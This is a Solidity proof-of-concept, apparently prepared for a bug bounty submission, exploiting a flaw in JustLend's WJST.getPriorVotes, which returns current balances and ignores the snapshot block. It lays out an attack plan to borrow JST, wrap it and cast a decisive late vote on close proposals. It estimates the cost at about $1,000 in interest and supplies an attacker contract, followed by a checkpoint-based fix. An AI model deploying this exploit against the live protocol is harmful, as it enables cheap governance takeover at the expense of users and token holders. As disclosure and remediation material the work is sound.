// SPDX-License-Identifier: MIT
pragma solidity ^0.5.12;

/**
 * @title JustLend Governance Vote Manipulation PoC
 * @notice Demonstrates how missing snapshot in WJST.getPriorVotes() 
 *         enables post-proposal vote manipulation
 *
 * VULNERABILITY: WJST.getPriorVotes(account, blockNumber) ignores blockNumber 
 *   and returns CURRENT balanceOf_[account] instead of historical balance.
 *   
 *   In standard Compound GovernorBravo, getPriorVotes returns the voting power 
 *   at a SPECIFIC past block using checkpoints. This ensures:
 *   - Votes are determined at proposal creation time (startBlock)
 *   - Acquiring tokens AFTER proposal creation doesn't grant voting power
 *   - Flash loans can't influence governance
 *   
 *   JustLend's WJST breaks this fundamental assumption.
 *
 * AFFECTED CODE:
 *   WJST.sol L93-96 (getPriorVotes returns current balance)
 *   GovernorBravoDelegate.sol L78  (propose threshold uses getPriorVotes)
 *   GovernorBravoDelegate.sol L278 (castVoteInternal uses getPriorVotes)
 *
 * SEVERITY: HIGH — Governance manipulation / Protocol takeover vector
 *
 * IMMUNEFI CATEGORY: Smart Contract - Governance voting result manipulation
 */

interface IERC20 {
    function balanceOf(address) external view returns (uint);
    function transfer(address, uint) external returns (bool);
    function approve(address, uint) external returns (bool);
    function transferFrom(address, address, uint) external returns (bool);
}

interface IWJST {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function balanceOf(address) external view returns (uint256);
    function getPriorVotes(address, uint256) external view returns (uint256);
}

interface IGovernorBravo {
    function castVote(uint proposalId, uint votes, uint8 support) external;
    function propose(
        address[] calldata targets,
        uint[] calldata values,
        string[] calldata signatures,
        bytes[] calldata calldatas,
        string calldata description
    ) external returns (uint);
    function state(uint proposalId) external view returns (uint8);
}

/**
 * @title GovernanceManipulationPoC
 *
 * ATTACK FLOW:
 * ============
 *
 * STANDARD (Compound) GOVERNANCE:
 *   Block 100: Proposal created, startBlock = 110
 *   Block 110: Snapshot taken — everyone's vote power fixed at this block
 *   Block 150: Attacker buys 500M JST, deposits to WJST  
 *   Block 150: Attacker tries to vote → getPriorVotes(attacker, 110) = 0
 *              (balance at block 110 was 0, so NO voting power) ✅ SECURE
 *
 * JUSTLEND (BROKEN) GOVERNANCE:
 *   Block 100: Proposal created, startBlock = 110
 *   Block 110: Voting begins
 *   Block 150: Attacker buys/borrows 500M JST, deposits to WJST
 *   Block 150: Attacker calls castVote → getPriorVotes(attacker, 110) = 500M
 *              (returns CURRENT balance, ignores block 110!) 
 *              ❌ ATTACKER CAN VOTE WITH TOKENS ACQUIRED AFTER PROPOSAL
 *
 * PRACTICAL ATTACK:
 *   1. Monitor governance for proposals nearing end of voting period
 *   2. Identify close votes (forVotes ≈ againstVotes)
 *   3. Borrow JST from JustLend protocol itself (collateral-backed loan)
 *   4. Deposit JST → WJST
 *   5. Cast decisive vote to swing the outcome
 *   6. WJST tokens locked until proposal resolves (voteFresh locks them)
 *   7. After proposal resolves, withdrawVotes() → withdraw WJST → repay loan
 *   8. Only cost = borrowing interest for the lock period
 *
 * WHY WJST LOCKING DOESN'T FULLY PREVENT THIS:
 *   - voteFresh() locks tokens: moves from balanceOf_ to lockOf_
 *   - Tokens unlock when proposal state >= 2 (Canceled/Defeated/Succeeded/etc)
 *   - If attacker votes near END of voting period:
 *     * Lock duration = remaining voting time (could be hours)
 *     * Cost = JST borrow interest for those hours (negligible)
 *   - Attacker swings vote at minimal cost
 *
 * ECONOMIC ANALYSIS:
 *   quorumVotes = 600,000,000 WJST (600M)
 *   To swing a vote, attacker needs fraction of quorum (e.g., 50M)
 *   Borrow 50M JST from JustLend @ ~5% APR
 *   Lock for 1 day = 50M * 5% / 365 = ~6,849 JST interest
 *   Cost to manipulate governance: ~$1,000 in interest (at $0.15/JST)
 *   Potential gain: Control protocol parameters worth $50M+ TVL
 */
contract GovernanceManipulationPoC {
    
    IERC20 public jst;          // JST token
    IWJST public wjst;          // WJST wrapper
    IGovernorBravo public governor;
    address public attacker;
    
    uint public targetProposalId;
    uint public votesUsed;

    constructor(address _jst, address _wjst, address _governor) public {
        jst = IERC20(_jst);
        wjst = IWJST(_wjst);
        governor = IGovernorBravo(_governor);
        attacker = msg.sender;
    }

    /**
     * @notice Step 1: Acquire voting power AFTER proposal is already active
     * @param amount Amount of JST to deposit as WJST
     * @dev In real attack, JST comes from borrowing on JustLend itself
     */
    function acquireVotingPower(uint amount) external {
        require(msg.sender == attacker, "only attacker");
        
        // Transfer JST from attacker (in real attack: from JustLend borrow)
        jst.transferFrom(msg.sender, address(this), amount);
        
        // Deposit JST → WJST
        jst.approve(address(wjst), amount);
        wjst.deposit(amount);
        
        // Now getPriorVotes(address(this), ANY_BLOCK) returns `amount`
        // Even though we didn't hold tokens when the proposal was created!
    }

    /**
     * @notice Step 2: Vote on an active proposal using post-creation tokens
     * @param proposalId The proposal to vote on
     * @param votes Number of votes to cast
     * @param support 0=against, 1=for, 2=abstain
     */
    function manipulateVote(uint proposalId, uint votes, uint8 support) external {
        require(msg.sender == attacker, "only attacker");
        
        // This SHOULD fail if we didn't hold tokens at proposal.startBlock
        // But it SUCCEEDS because getPriorVotes returns CURRENT balance
        governor.castVote(proposalId, votes, support);
        
        targetProposalId = proposalId;
        votesUsed = votes;
    }

    /**
     * @notice Step 3: After proposal resolves, reclaim tokens
     */
    function reclaimTokens() external {
        require(msg.sender == attacker, "only attacker");
        require(governor.state(targetProposalId) >= 2, "proposal still active");
        
        // Unlock votes
        wjst.withdraw(votesUsed);  // This would need withdrawVotes first
        
        // Return JST to attacker (to repay loan)
        uint balance = jst.balanceOf(address(this));
        jst.transfer(attacker, balance);
    }

    /**
     * @notice Demonstrate the bug: getPriorVotes ignores blockNumber
     */
    function demonstrateBug() external view returns (
        uint currentBalance,
        uint priorVotesBlock0,
        uint priorVotesBlock100,
        uint priorVotesBlock999999,
        bool allEqual
    ) {
        currentBalance = wjst.balanceOf(address(this));
        priorVotesBlock0 = wjst.getPriorVotes(address(this), 0);
        priorVotesBlock100 = wjst.getPriorVotes(address(this), 100);
        priorVotesBlock999999 = wjst.getPriorVotes(address(this), 999999);
        
        // ALL of these return the same value (current balance)
        // because blockNumber is completely ignored
        allEqual = (currentBalance == priorVotesBlock0) && 
                   (currentBalance == priorVotesBlock100) && 
                   (currentBalance == priorVotesBlock999999);
    }
}

/**
 * ===========================================
 * FIX SUGGESTION (Required by Immunefi rules)
 * ===========================================
 *
 * Implement checkpoint-based voting power tracking in WJST.sol,
 * matching the pattern from Compound's Comp.sol:
 *
 * ```solidity
 * // Add checkpoint storage
 * struct Checkpoint {
 *     uint32 fromBlock;
 *     uint256 votes;
 * }
 * mapping(address => mapping(uint32 => Checkpoint)) public checkpoints;
 * mapping(address => uint32) public numCheckpoints;
 *
 * // Update _writeCheckpoint on every balance change (deposit, withdraw, transfer)
 * function _writeCheckpoint(address account, uint256 newVotes) internal {
 *     uint32 blockNumber = safe32(block.number);
 *     uint32 nCheckpoints = numCheckpoints[account];
 *     if (nCheckpoints > 0 && checkpoints[account][nCheckpoints - 1].fromBlock == blockNumber) {
 *         checkpoints[account][nCheckpoints - 1].votes = newVotes;
 *     } else {
 *         checkpoints[account][nCheckpoints] = Checkpoint(blockNumber, newVotes);
 *         numCheckpoints[account] = nCheckpoints + 1;
 *     }
 * }
 *
 * // Fix getPriorVotes to use binary search on checkpoints
 * function getPriorVotes(address account, uint256 blockNumber) public view returns (uint256) {
 *     require(blockNumber < block.number, "not yet determined");
 *     uint32 nCheckpoints = numCheckpoints[account];
 *     if (nCheckpoints == 0) return 0;
 *     // ... binary search for checkpoint at or before blockNumber ...
 * }
 * ```
 *
 * This is the STANDARD implementation from Compound's Comp.sol.
 * JustLend already has Comp.sol in their repo at Governance/Comp.sol
 * which contains the correct checkpoint implementation.
 *
 * The fix requires:
 * 1. Add checkpoint storage to WJST
 * 2. Call _writeCheckpoint on deposit(), withdraw(), transfer(), voteFresh(), withdrawVotesFresh()
 * 3. Implement proper getPriorVotes() with binary search
 */
